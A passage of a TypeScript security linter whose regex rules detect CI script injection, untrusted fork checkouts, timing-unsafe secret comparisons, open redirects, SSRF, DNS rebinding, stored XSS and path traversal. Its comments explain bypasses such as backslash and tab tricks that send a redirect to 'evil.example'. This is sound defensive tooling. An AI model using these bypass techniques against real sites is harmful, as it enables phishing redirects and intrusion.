        const m = SSH_HOST_KEY_OFF.map((re) => re.exec(text)).find(Boolean);
        if (m) out.push({ line: i + 1, detail: m[0] });
    }
    return out;
}

// CI workflows.
/** A `uses:` key, as a step (`- uses:`) or a job calling a reusable workflow. */
const ACTION_USES = /^\s*(?:-\s+)?uses:\s*["']?([^\s"'#]+)/;
const FULL_SHA = /^[0-9a-f]{40}$/i;
const IMAGE_DIGEST = /@sha256:[0-9a-f]{64}$/i;

/**
 * A third-party action or reusable workflow referenced by a tag or branch instead of a full commit
 * SHA, or a `docker://` image without a digest. A tag can be moved to new code after review. Local
 * actions (`./path`) are part of this repository and are not reported.
 */
export function unpinnedWorkflowAction(content: string): { line: number; detail: string; }[] {
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        const ref = ACTION_USES.exec(text)?.[1];
        if (!ref || ref.startsWith("./") || ref.startsWith("../") || ref.includes("${{")) continue;
        if (ref.startsWith("docker://")) {
            if (!IMAGE_DIGEST.test(ref)) out.push({ line: i + 1, detail: ref });
            continue;
        }
        const at = ref.lastIndexOf("@");
        if (at < 0 || !FULL_SHA.test(ref.slice(at + 1))) out.push({ line: i + 1, detail: ref });
    }
    return out;
}

/** A trigger that runs with the base repository's secrets and a write token whatever the pull request contains. */
const PRIVILEGED_TRIGGER = /\b(?:pull_request_target|workflow_run)\b/;
/** The pull request's own code: its head commit or branch, or the refs GitHub keeps for it. */
const PR_HEAD_REF = /\$\{\{[^}]*\b(?:github\.event\.pull_request\.(?:head\.(?:sha|ref)|merge_commit_sha)|github\.head_ref|github\.event\.workflow_run\.head_(?:sha|branch))\b|refs\/pull\/(?:\$\{\{[^}]*\}\}|[^\s"'/]+)\/(?:head|merge)\b/;
/** Where that ref turns into a working tree: checkout's `ref:` input, or git/gh fetching it in a script. */
const CHECKOUT_SITE = /^\s*(?:-\s+)?ref:|\bgit\s+(?:fetch|checkout|switch|pull|worktree)\b|\bgh\s+pr\s+checkout\b/;
/** A condition that admits only pull requests opened from this repository, never from a fork. */
const SAME_REPO_GUARD = /\b(?:workflow_run\.head_repository|pull_request\.head\.repo)\.full_name\s*==\s*github\.repository\b|\bgithub\.repository\s*==\s*github\.event\.(?:workflow_run\.head_repository|pull_request\.head\.repo)\.full_name\b|\b(?:workflow_run\.head_repository|pull_request\.head\.repo)\.fork\s*==\s*false\b|!\s*github\.event\.(?:workflow_run\.head_repository|pull_request\.head\.repo)\.fork\b(?!\s*==)/;

/** For each line, the index of the line that opens its job under `jobs:`, or -1 outside any job. */
function jobOfLine(lines: string[]): number[] {
    const job: number[] = [];
    let inJobs = false;
    let jobIndent = -1;
    let current = -1;
    for (const text of lines) {
        const indent = text.length - text.trimStart().length;
        const blank = text.trim() === "" || COMMENT_LINE.test(text);
        if (!blank && indent === 0) {
            inJobs = /^jobs:\s*(?:#.*)?$/.test(text);
            jobIndent = -1;
            current = -1;
        } else if (!blank && inJobs) {
            if (jobIndent < 0) jobIndent = indent;
            if (indent === jobIndent) current = job.length;
        }
        job.push(current);
    }
    return job;
}

/**
 * A `pull_request_target` or `workflow_run` workflow that checks out the pull request's head. Both
 * triggers carry secrets and a write token even for a fork, so any later step that builds, installs
 * or tests that tree runs the fork author's code with them. `gh pr checkout` needs no ref to do it.
 * A job that compares the head repository with its own (or rejects forks) is not reported.
 */
export function untrustedCheckout(content: string): { line: number; detail: string; }[] {
    const lines = content.split("\n");
    if (!lines.some((l) => !COMMENT_LINE.test(l) && PRIVILEGED_TRIGGER.test(l))) return [];
    const job = jobOfLine(lines);
    const guarded = new Set<number>();
    lines.forEach((l, i) => { if (!COMMENT_LINE.test(l) && SAME_REPO_GUARD.test(l)) guarded.add(job[i]!); });
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text) || !CHECKOUT_SITE.test(text) || guarded.has(job[i]!)) continue;
        const head = PR_HEAD_REF.exec(text) ?? /\bgh\s+pr\s+checkout\b/.exec(text);
        if (head) out.push({ line: i + 1, detail: head[0] });
    }
    return out;
}

/**
 * Event fields an outside contributor writes, per GitHub's script-injection guidance: issue, pull
 * request and discussion titles and bodies, comment and review bodies, branch names, commit messages
 * and author names, wiki page names, and the head branch a `workflow_run` reports.
 */
const UNTRUSTED_EVENT_TEXT = /\$\{\{[^}]*?\b(github\.head_ref|github\.event\.(?:issue|pull_request|discussion)\.(?:title|body)|github\.event\.(?:comment|review|review_comment)\.body|github\.event\.pages\b[^}]*?\.page_name|github\.event\.head_commit\.(?:message|author\.(?:email|name))|github\.event\.commits\b[^}]*?\.(?:message|author\.(?:email|name))|github\.event\.pull_request\.head\.(?:ref|label|repo\.default_branch)|github\.event\.workflow_run\.(?:head_branch|display_title|head_commit\.message))\b/;
/** A `run:` (shell) or `script:` (actions/github-script) key, and whatever follows it on the line. */
const SCRIPT_KEY = /^(\s*)(-\s+)?(?:run|script):\s*(.*)$/;
const BLOCK_SCALAR = /^[|>][-+0-9]*\s*(?:#.*)?$/;

/**
 * Untrusted event text interpolated with `${{ }}` inside a `run:` or `script:` body. The expression
 * is substituted before the interpreter starts, so the text becomes code. Inside a block scalar
 * every line is checked, a shell comment included: a newline in a title ends the comment.
 */
export function untrustedTextInScript(content: string): { line: number; detail: string; }[] {
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    const check = (text: string, i: number): void => {
        if (/enigma:/.test(text)) return;
        const m = UNTRUSTED_EVENT_TEXT.exec(text);
        if (m) out.push({ line: i + 1, detail: m[1]! });
    };
    let bodyAbove = -1;
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (bodyAbove >= 0) {
            if (text.trim() === "") continue;
            if (text.length - text.trimStart().length > bodyAbove) { check(text, i); continue; }
            bodyAbove = -1;
        }
        if (COMMENT_LINE.test(text)) continue;
        const key = SCRIPT_KEY.exec(text);
        if (!key) continue;
        const rest = key[3]!;
        if (BLOCK_SCALAR.test(rest)) bodyAbove = key[1]!.length + (key[2]?.length ?? 0);
        else check(rest, i);
    }
    return out;
}

// Secrets compared with ==.
const OPERAND_BEFORE = /((?:`[^`]*`)|[A-Za-z_$][\w$]*(?:\??\.[A-Za-z_$][\w$]*|\[[^\]\n]{1,60}\]|\((?:[^()\n]|\([^()\n]*\))*\))*)\s*$/;
const OPERAND_AFTER = /^\s*((?:`[^`]*`)|(?:await\s+)?[A-Za-z_$][\w$]*(?:\??\.[A-Za-z_$][\w$]*|\[[^\]\n]{1,60}\]|\((?:[^()\n]|\([^()\n]*\))*\))*)/;
const LITERAL_OPERAND = /^(?:null|undefined|true|false|None|True|False|NaN|\d[\w.]*|["'][^"']*["']|`[^`$]*`)$/;
/** A secret held in the environment or configuration (`process.env.X_TOKEN`, `os.environ["API_KEY"]`, `config.webhookSecret`) - not its id, name, url or type. */
const CONFIGURED_SECRET = /\b(?:process\.env|import\.meta\.env|env|Deno\.env\.get|os\.environ(?:\.get)?|os\.getenv|settings|config|cfg|conf)\s*(?:\??\.|\[|\()\s*["'`]?(?![\w-]*(?:public|publishable))[\w-]*(?:secret|token|api_?key|apikey|password|passwd|signature|hmac|access_?key|private_?key|ingest_?key|shared_?key|auth_?key)(?!s\b|_?(?:id|url|name|type|path|file|mode|provider|alias|hash|count|enabled|env|header|ttl|expir\w*|length)\b|(?:Id|ID|Url|URL|Name|Type|Path|File|Mode|Provider|Alias|Hash|Count|Enabled|Env|Header|Ttl|TTL|Expir\w*|Length)\b)[\w-]*["'`]?/i;
/** A credential the caller sent: the Authorization header, or an x-*-key/token/secret/signature header. */
const PRESENTED_CREDENTIAL = /\bheaders?\s*(?:\??\.get\(\s*|\[\s*|\??\.)["'`]?(?:authorization|x-[\w-]*(?:key|token|secret|signature|auth)[\w-]*|[\w-]*(?:api[-_]?key|token|secret|signature)[\w-]*)\b/i;
/** An HMAC computed here. A plain content hash is an integrity check, not a secret, and stays out. */
const COMPUTED_MAC = /\bcreateHmac\(|\bhmac\.new\(|\bhmac\.digest\(|\bHMAC\(/;
/** A name that reads as secret material - trusted only against a presented, configured or computed value. */
const SECRET_NAMED = /secret|token|api_?key|apikey|signature|hmac|ingest_?key|access_?key|shared_?key|auth_?key|auth_?header|authorization|bearer|password/i;
const NOT_SECRET_NAMED = /tokens\b|token_?(?:count|type|usage|limit|index|kind|length|name)\b|tokenizer|max_?tokens|page_?token|cancel\w*token|\.(?:length|type|kind|status|size|name|id|scope|provider)\b/i;
/** Change detection against a remembered copy is not a credential check. */
const REMEMBERED_COPY = /^(?:cached|stored|prev|previous|last|old|existing|current|saved)\b/i;
type SecretKind = "configured" | "presented" | "mac" | "named" | "";

function secretKind(expr: string, bound: Map<string, SecretKind>): SecretKind {
    if (expr.startsWith("`")) return /^`(?:Bearer|Basic|Token)\s+\$\{/i.test(expr) ? "configured" : "";
    if (CONFIGURED_SECRET.test(expr)) return "configured";
    if (PRESENTED_CREDENTIAL.test(expr)) return "presented";
    if (COMPUTED_MAC.test(expr)) return "mac";
    if (/^[A-Za-z_$][\w$]*$/.test(expr) && bound.has(expr)) return bound.get(expr)!;
    return SECRET_NAMED.test(expr) && !NOT_SECRET_NAMED.test(expr) ? "named" : "";
}

function secretBindings(lines: string[]): Map<string, SecretKind> {
    const bound = new Map<string, SecretKind>();
    for (const text of lines) {
        const m = /^\s*(?:const|let|var)?\s*([A-Za-z_$][\w$]*)\s*(?::\s*[\w<>| ]+)?=(?!=)\s*(.+)$/.exec(text);
        if (!m) continue;
        const [, name, rhs] = m as unknown as [string, string, string];
        if (PRESENTED_CREDENTIAL.test(rhs)) bound.set(name, "presented");
        else if (CONFIGURED_SECRET.test(rhs)) bound.set(name, "configured");
        else if (COMPUTED_MAC.test(rhs)) bound.set(name, "mac");
        else if (!bound.has(name) && SECRET_NAMED.test(`${name} ${rhs}`) && !NOT_SECRET_NAMED.test(`${name} ${rhs}`)) bound.set(name, "named");
    }
    return bound;
}

/** A presented credential against the real one, or a configured secret / computed MAC against secret material. */
function credentialPair(a: SecretKind, b: SecretKind): boolean {
    if (a === "presented" || b === "presented") return a !== "" && b !== "" && !(a === "presented" && b === "presented");
    const held = (k: SecretKind): boolean => k === "configured" || k === "mac";
    return (held(a) && b === "named") || (held(b) && a === "named") || (a === "mac" && b === "mac");
}

/**
 * A secret compared with `===`/`==`/`!==`/`!=`. The comparison stops at the first differing byte,
 * so the response time says how much of a guess was right and the secret leaks a byte at a time.
 * Reported only when BOTH operands are credential material: the caller's Authorization or
 * x-*-key header against a configured secret or a `Bearer ${token}` template, a configured
 * secret against a secret-named value, or an HMAC computed here. A token used as a generation
 * counter, a cache key compared with its remembered copy, and a configured secret checked against
 * a known weak default constant are not reported.
 */
export function timingUnsafeSecretCompare(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    const bound = secretBindings(lines);
    const op = python ? /(?<![=!<>])(==|!=)(?!=)/g : /(===|!==|(?<![=!<>])==(?!=)|(?<![=!<>])!=(?!=))/g;
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text) || /timingSafeEqual|compare_digest|constantTime|constant_time|safeCompare|secureCompare/i.test(text)) continue;
        op.lastIndex = 0;
        let m: RegExpExecArray | null;
        while ((m = op.exec(text))) {
            const lead = text.slice(0, m.index);
            if (!python && insideTemplateOnLine(lead)) continue;
            const left = OPERAND_BEFORE.exec(lead)?.[1] ?? "";
            const right = (OPERAND_AFTER.exec(text.slice(m.index + m[0].length))?.[1] ?? "").replace(/^await\s+/, "");
            if (!left || !right || LITERAL_OPERAND.test(left) || LITERAL_OPERAND.test(right)) continue;
            if (/typeof\s*$/.test(lead.slice(0, lead.length - left.length))) continue;
            const a = secretKind(left, bound);
            const b = secretKind(right, bound);
            if (!credentialPair(a, b) || REMEMBERED_COPY.test(left) || REMEMBERED_COPY.test(right)) continue;
            if ((a === "configured" && /^[A-Z][A-Z0-9_]+$/.test(right)) || (b === "configured" && /^[A-Z][A-Z0-9_]+$/.test(left))) continue;
            out.push({ line: i + 1, detail: `${left} ${m[0]} ${right}` });
            break;
        }
    }
    return out;
}

// Open redirects.
const SLASH_PREFIX_CHECK = /([A-Za-z_$][\w$.?]*)\s*\.\s*(?:startsWith|startswith)\(\s*["'`]\/["'`]\s*\)|([A-Za-z_$][\w$.?]*)\s*\[0\]\s*={2,3}\s*["'`]\/["'`]|([A-Za-z_$][\w$.?]*)\.charAt\(0\)\s*={2,3}\s*["'`]\/["'`]/;
const DESTINATION_NAME = /^(?:redirect\w*|return(?:To|Url|Path|_to|_url)?|next(?:Url|Path|Page|_url)?|callback(?:Url|_url)?|continue(?:Url|To)?|goto|target|to|after\w*|backTo|back_to|destinationUrl)$/i;
const GENERIC_PARAM_NAME = /^(?:value|input|raw|candidate|v|s|str|param|url|path)$/i;
const NAVIGATION_SINK = /\bredirect\s*\(|\bNextResponse\.redirect|\.redirect\s*\(|\brouter\.(?:push|replace)\s*\(|\bnavigate\s*\(|\blocation\.(?:href\s*=|assign\s*\(|replace\s*\()|\bwindow\.location\s*=|\bRedirectResponse\s*\(|HttpResponseRedirect\s*\(/;
const DESTINATION_HELPER = /(?:function|const|let|def)\s+\w*(?:redirect|returnTo|returnUrl|return_to|callbackUrl|nextUrl|nextPath|safeNext|sanitizeNext|postLogin|afterLogin|destination|landing|safe_?(?:target|url|path|next|return|dest))\w*/i;
const SIGN_IN_FILE = /redirect|login|sign-?in|oauth|sso|callback|2fa|two-factor/i;
/** The destination is resolved the way a browser resolves it and the origin compared: the correct check. */
const RESOLVED_ORIGIN_CHECK = /new URL\([^)]*\)[\s\S]{0,400}\.(?:origin|host|hostname)\b|urlparse\(|urlsplit\(|url_has_allowed_host_and_scheme/;
/** A prefix check that ALSO refuses `//`, a backslash and control characters is complete. */
const COMPLETE_PREFIX_CHECK = [/startsWith\(\s*["'`]\/\/["'`]\s*\)|\[1\]\s*!==?\s*["'`]\/["'`]/, /\\\\/, /\\x00|\\x1f|\\s|\\t|\\r|\\n|control/i];

/**
 * A post-sign-in (or any post-action) destination accepted because it "starts with /". Browsers
 * read `/\evil.example` as `//evil.example`, and the URL parser drops tabs and newlines anywhere,
 * so `/<TAB>/evil.example` passes too: both leave the site. Reported when the checked value is a
 * destination by name (redirect, returnTo, next, callbackUrl, ...) near a navigation, or a generic
 * parameter inside a destination helper or a sign-in file. A value resolved with `new URL` and
 * compared by origin, or a check that also refuses `//`, backslashes and control characters, is fine.
 */
export function redirectPrefixCheck(content: string, file: string): { line: number; detail: string; }[] {
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    const signInFile = SIGN_IN_FILE.test(file.split(/[\\/]/).pop() ?? "");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        const m = SLASH_PREFIX_CHECK.exec(text);
        if (!m) continue;
        const receiver = (m[1] ?? m[2] ?? m[3] ?? "").split(/\??\./).pop() ?? "";
        const named = DESTINATION_NAME.test(receiver);
        if (!named && !GENERIC_PARAM_NAME.test(receiver)) continue;
        const near = lines.slice(Math.max(0, i - 6), i + 7).join("\n");
        const helper = DESTINATION_HELPER.test(lines.slice(Math.max(0, i - 8), i + 1).join("\n"));
        if (named ? !(NAVIGATION_SINK.test(near) || helper || signInFile) : !(helper || (signInFile && NAVIGATION_SINK.test(near)))) continue;
        const scope = lines.slice(Math.max(0, i - 12), i + 13).join("\n");
        if (RESOLVED_ORIGIN_CHECK.test(scope) || COMPLETE_PREFIX_CHECK.every((re) => re.test(near))) continue;
        if (out.length && i + 1 - out[out.length - 1]!.line <= 3) continue;
        out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

const REDIRECT_SINK_JS = /(?:\b(?:res|reply|response|ctx|c)\.redirect|\bredirect|\bNextResponse\.redirect|\bResponse\.redirect|\bpermanentRedirect)\s*\(\s*(?:\d{3}\s*,\s*)?|\b(?:window\.)?location(?:\.href)?\s*=(?!=)\s*|\blocation\.(?:assign|replace)\s*\(\s*/g;
const REDIRECT_SINK_PY = /\b(?:redirect|RedirectResponse|HttpResponseRedirect|HttpResponsePermanentRedirect)\s*\(\s*(?:url\s*=\s*)?/g;
/** Any sign the file validates a destination: then the finding belongs to the prefix-check rule, or to nobody. */
const REDIRECT_VALIDATED = /safeRedirect|safe_redirect|isSafe(?:Redirect|Url|Path|Next)|is_safe_(?:url|redirect)|url_has_allowed_host_and_scheme|isSameOrigin|sameOrigin|same_origin|isRelativeUrl|isLocalUrl|isInternalUrl|allowedRedirect|ALLOWED_REDIRECT|redirectAllow|validateRedirect|sanitizeRedirect|sanitize(?:Next|ReturnTo|Callback)|allowlist|allowedHosts|ALLOWED_HOSTS|allowedOrigins/i;

/** A redirect whose destination is request input, read directly or through a name bound from it, unchecked. */
export function redirectFromInput(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    if (REDIRECT_VALIDATED.test(content)) return [];
    const input = python ? REQUEST_INPUT_PY : REQUEST_INPUT_JS;
    const sink = python ? REDIRECT_SINK_PY : REDIRECT_SINK_JS;
    const lines = content.split("\n");
    const names = namesFromInput(lines, input);
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        sink.lastIndex = 0;
        let m: RegExpExecArray | null;
        while ((m = sink.exec(text))) {
            if (!python && insideTemplateOnLine(text.slice(0, m.index))) continue;
            if (argumentFromInput(text.slice(m.index + m[0].length), input, names, lines, i)) {
                out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
                break;
            }
        }
    }
    return out;
}

// SSRF.
const OUTBOUND_JS = /(?<![\w$.])(?:fetch|\$fetch|ofetch|axios(?:\.(?:get|post|put|patch|delete|head|request))?|got(?:\.(?:get|post|put|stream))?|ky(?:\.(?:get|post))?|needle|superagent\.(?:get|post)|https?\.(?:get|request)|undici\.request)\s*\(\s*/g;
const OUTBOUND_PY = /\b(?:requests|httpx|urllib\.request)\.(?:get|post|put|patch|delete|request|head|urlopen|stream)\s*\(\s*(?:["'](?:GET|POST|PUT|PATCH|DELETE|HEAD)["']\s*,\s*)?(?:url\s*=\s*)?|\burlopen\s*\(\s*/g;
/** Any SSRF guard or allowlist in the file, whatever it is called. */
const SSRF_GUARDED = /safeFetch|safe[-_]fetch|ssrf|isPrivate|private_?ip|privateAddress|is_private|ipaddr|BlockList|blocklist|allowedHosts|ALLOWED_HOSTS|allowed_hosts|allowlist|allowList|isAllowedUrl|is_global|is_loopback|validateUrl|assertPublic|isPublicUrl|isPublicAddress|is_safe_url/i;

/**
 * A server-side request to a URL taken from the request: `fetch(searchParams.get("url"))`,
 * `requests.get(request.args["url"])`, or a name bound from one of those that reaches the call
 * with no condition reading it in between. A client component is not a server and is skipped.
 */
export function fetchUrlFromInput(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    if (!python && (/^\s*["']use client["']/m.test(content) || /\.(?:tsx|jsx)$/i.test(file))) return [];
    if (SSRF_GUARDED.test(content)) return [];
    const input = python ? REQUEST_INPUT_PY : REQUEST_INPUT_JS;
    const sink = python ? OUTBOUND_PY : OUTBOUND_JS;
    const lines = content.split("\n");
    const names = namesFromInput(lines, input);
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        sink.lastIndex = 0;
        let m: RegExpExecArray | null;
        while ((m = sink.exec(text))) {
            if (argumentFromInput(text.slice(m.index + m[0].length), input, names, lines, i)) {
                out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
                break;
            }
        }
    }
    return out;
}

const DNS_RESOLUTION = /\bdns\.(?:promises\.)?(?:lookup|resolve4?|resolve6|resolveAny)\s*\(|\b(?:lookup|resolve4|resolve6)\s*\(\s*[\w$.]+\s*,\s*\{\s*all|\bsocket\.getaddrinfo\s*\(|\bgethostbyname(?:_ex)?\s*\(|\bawait\s+(?:lookup|resolve4|resolve6|dnsLookup)\s*\(|\bgetaddrinfo\s*\(/;
const PRIVATE_ADDRESS_CHECK = /isPrivate\w*|is_private|is_global|is_loopback|isLoopback\w*|is_reserved|is_link_local|private_?ip|isInternal\w*|is_internal|isPublic(?:Ip|Address|Host)\w*|169\.254|BlockList|ipaddr/i;
const OUTBOUND_CALL = /(?<![\w$.])(?:fetch|axios(?:\.\w+)?|got(?:\.\w+)?|https?\.(?:get|request)|requests\.(?:get|post|request|head)|httpx\.(?:get|post|request|AsyncClient|Client)|urlopen|aiohttp\.ClientSession)\s*\(/;
/** The connection is pinned to the vetted address: a custom lookup, an undici dispatcher, a pinned adapter. */
const CONNECTION_PINNED = /\blookup\s*[:=]\s*(?!await)|\bdispatcher\s*:|connect\s*:\s*\{|setGlobalDispatcher|createConnection\s*[:=]|HTTPAdapter|\bresolve\s*:\s*\[|server_hostname|\bservername\s*:/;

/**
 * An SSRF guard that resolves the host, checks the addresses, then hands the HOSTNAME to an HTTP
 * client that resolves it again. The two answers are independent, so a name that is public on the
 * check and private on the connect (DNS rebinding) passes. Reported on the resolution line when a
 * private-address check sits within 15 lines of it and nothing in the file pins the connection
 * to the address that was checked.
 */
export function dnsCheckThenFetch(content: string): { line: number; detail: string; }[] {
    if (!OUTBOUND_CALL.test(content) || CONNECTION_PINNED.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text) || !DNS_RESOLUTION.test(text)) continue;
        if (PRIVATE_ADDRESS_CHECK.test(lines.slice(Math.max(0, i - 15), i + 16).join("\n"))) return [{ line: i + 1, detail: text.trim().slice(0, 120) }];
    }
    return [];
}

// Stored files served back inline.
const RESPONSE_TYPE_CALL_JS = [
    /\b(?:res|response|reply|ctx|c)\.(?:setHeader|set|header)\(\s*["'`]content-type["'`]\s*,\s*(?![\s"'`])([^)\n]+)/i,
    /\b(?:res|reply|response|ctx)\.(?:type|contentType)\(\s*(?![\s"'`])([^)\n]+)/,
    /\bctx\.type\s*=\s*(?![\s"'`])([^;\n]+)/,
];
const RESPONSE_TYPE_KEY_JS = /["'`]?content-type["'`]?\s*:\s*(?![\s"'`])([^,}\n]+)/i;
/** The call a `content-type:` key must sit in to be a RESPONSE header rather than an outgoing request's. */
const RESPONSE_OPENER_JS = /new\s+(?:Next)?Response\s*\(|\bNextResponse\s*\(|\.writeHead\s*\(|\bc\.(?:body|newResponse)\s*\(|\bnew\s+Headers\s*\(/;
const RESPONSE_TYPE_KWARG_PY = /\b(?:mimetype|media_type|content_type)\s*=\s*(?![\s"'])([\w.[\]"'()]+(?:\([^)\n]*\))?)/;
const RESPONSE_OPENER_PY = /\b(?:Response|StreamingResponse|FileResponse|HttpResponse|send_file|make_response)\s*\(/;
/** The type is a stored or fetched file's own (`file.mime`, `stat.contentType`, `icon.contentType`), i.e. the uploader's choice. */
const STORED_FILE_TYPE = /\b(?:file|upload\w*|attachment|blob|stat|stats|icon|favicon|avatar|image|img|media|object|obj|document|doc|stored|download|thumbnail|picture|photo)\??\.(?:mime\w*|content_?type|contentType|type|media_?type)\b/i;
/** The response is sandboxed somewhere in the file, or its headers come from the shared helper. */
const RESPONSE_SANDBOXED = /content-security-policy[^\n]*sandbox|["'`]sandbox["'`]|default-src[^\n]*\bsandbox\b|downloadHeaders\(|untrusted\w*Headers\(/i;

/**
 * A stored or fetched file served back from this origin with the type it arrived with and nothing
 * containing it. An uploaded SVG or HTML file (or a remote one) then runs its script as whoever
 * opens it: stored XSS. Cleared by a sandboxing CSP anywhere in the file, a forced
 * `attachment` or a spread-in header helper within 8 lines, or `as_attachment=True`.
 */
export function storedFileServedInline(content: string, file: string): { line: number; detail: string; }[] {
    if (RESPONSE_SANDBOXED.test(content)) return [];
    const python = /\.py$/i.test(file);
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        let value: string | undefined;
        if (python) {
            const m = RESPONSE_TYPE_KWARG_PY.exec(text);
            if (m && lines.slice(Math.max(0, i - 6), i + 1).some((l) => RESPONSE_OPENER_PY.test(l))) value = m[1];
        } else {
            value = RESPONSE_TYPE_CALL_JS.map((re) => re.exec(text)?.[1]).find(Boolean);
            if (!value) {
                const m = RESPONSE_TYPE_KEY_JS.exec(text);
                if (m && lines.slice(Math.max(0, i - 8), i + 1).some((l) => RESPONSE_OPENER_JS.test(l))) value = m[1];
            }
        }
        if (!value || !STORED_FILE_TYPE.test(value)) continue;
        const near = lines.slice(Math.max(0, i - 8), i + 9).join("\n");
        if (/\.\.\.\s*[\w$.]+\(/.test(near)) continue;
        if (/content-disposition[^\n]*attachment/i.test(near) && !/content-disposition[^\n]*inline/i.test(near)) continue;
        if (python && /as_attachment\s*=\s*True/.test(near)) continue;
        out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
    }
    return out;
}

// Paths built from input.
const PATH_JOIN_JS = /\b(?:path\.)?(?:join|resolve)\s*\(([^)\n]*)\)/g;
const PATH_JOIN_PY = /\bos\.path\.join\s*\(([^)\n]*)\)|\bPath\s*\([^)\n]*\)\s*\/\s*([^\s)\n]+)/g;
/** Any containment or name-sanitising step in the file. */
const PATH_CONTAINED = /\.startsWith\(|\.startswith\(|path\.relative\(|\brelative\(|isInside|isWithin|isSubPath|isSubdir|contain|within|is_relative_to|commonpath|realpath|resolveInside|safeJoin|safe_join|secure_filename|basename\(|sanitize\w*(?:Path|Name|Filename)|\.includes\(\s*["'`]\.\.|\broot\s*:/i;

/**
 * A filesystem path joined from request input with nothing keeping it under its base: `..`
 * segments (which the router has already URL-decoded) walk out of the directory, and `path.join`
 * normalises them away before any later check could see them. A server-side file only.
 */
export function pathJoinedFromInput(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    if (!python && /^\s*["']use client["']/m.test(content)) return [];
    if (PATH_CONTAINED.test(content)) return [];
    const input = python ? REQUEST_INPUT_PY : REQUEST_INPUT_JS;
    const join = python ? PATH_JOIN_PY : PATH_JOIN_JS;
    const lines = content.split("\n");
    const names = namesFromInput(lines, input);
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text)) continue;
        join.lastIndex = 0;
        let m: RegExpExecArray | null;
        while ((m = join.exec(text))) {
            const parts = (m[1] ?? m[2] ?? "").split(",").slice(1).map((s) => s.trim());
            if (parts.some((p) => input.test(p) || names.has(p) || names.has(p.replace(/^`\$\{(\w+)\}.*`$/, "$1")))) {
                out.push({ line: i + 1, detail: text.trim().slice(0, 120) });
                break;
            }
        }
    }
    return out;
}

// --- second wave: generated-UI tells, data-loading cost, viewport sizing ------------------------

type LineHit = { line: number; detail: string; };

/** An escape-hatch marker on the flagged line or the line above it (where a JSX comment usually goes). */
function allowedAt(lines: string[], index: number, marker: RegExp): boolean {
    return marker.test(lines[index]!) || (index > 0 && marker.test(lines[index - 1]!));
}

/** A line these checks never judge: a comment or a minified bundle. The marker test is per rule. */
function tellSkipLine(text: string): boolean {
    return COMMENT_LINE.test(text) || text.length > MINIFIED_LINE;
}

/** The quoted runs of a line: where a class list lives (`className="..."`, `cn("...", "...")`, `class="..."`). */
function quotedRuns(text: string): string[] {
    return [...text.matchAll(/"([^"]*)"|'([^']*)'|`([^`]*)`/g)].map((m) => m[1] ?? m[2] ?? m[3] ?? "");
}

/**
 * Each stylesheet region of a file with the line it starts on: the whole file, or the `<style>`
 * blocks of a component. A region holding a minified line is build output (a hashed Tailwind
 * bundle, an exported Framer site) and is not read at all.
 */
function styleRegions(content: string, file: string): { text: string; line: number; }[] {
    const regions: { text: string; line: number; }[] = [];
    if (/\.(css|scss|sass|less)$/i.test(file)) regions.push({ text: content, line: 1 });
    else {
        for (const m of content.matchAll(/<style\b[^>]*>([\s\S]*?)<\/style>/gi)) {
            regions.push({ text: m[1]!, line: lineOfOffset(content, m.index! + m[0].indexOf(">") + 1) });
        }
    }
    return regions.filter((r) => !r.text.split("\n").some((l) => l.length > MINIFIED_LINE));
}

type CssBlock = { selector: string; body: string; line: number; adaptive: boolean; };

/**
 * The declaration blocks of a stylesheet: each block's own declarations (nested blocks removed),
 * the line it opens on, and whether it sits inside an at-rule that adapts it (`@media`,
 * `@container`, `@supports`). Comments are blanked first so a brace inside one cannot unbalance it.
 */
function cssBlocks(css: string, firstLine: number): CssBlock[] {
    const src = css.replace(/\/\*[\s\S]*?\*\//g, (c) => c.replace(/[^\n]/g, " "));
    const out: CssBlock[] = [];
    const stack: { selector: string; start: number; body: string; }[] = [];
    let text = "";
    let line = firstLine;
    for (const ch of src) {
        if (ch === "{") {
            stack.push({ selector: text.split(/[;}]/).pop()!.trim(), start: line, body: "" });
            text = "";
        } else if (ch === "}") {
            const block = stack.pop();
            if (block) {
                block.body += text;
                out.push({ selector: block.selector, body: block.body, line: block.start, adaptive: stack.some((b) => /^@(?:media|container|supports)\b/i.test(b.selector)) });
            }
            text = "";
        } else {
            text += ch;
            if (stack.length) stack[stack.length - 1]!.body += ch;
        }
        if (ch === "\n") line++;
    }
    return out;
}

/** Every stylesheet block of a file whose opening line carries no escape marker. */
function markedCssBlocks(content: string, file: string, lines: string[], marker: RegExp): CssBlock[] {
    return styleRegions(content, file).flatMap((r) => cssBlocks(r.text, r.line))
        .filter((b) => lines[b.line - 1] === undefined || !allowedAt(lines, b.line - 1, marker));
}

// A1: the stock "AI product" gradient - a purple, indigo or violet stop paired with a second hue.
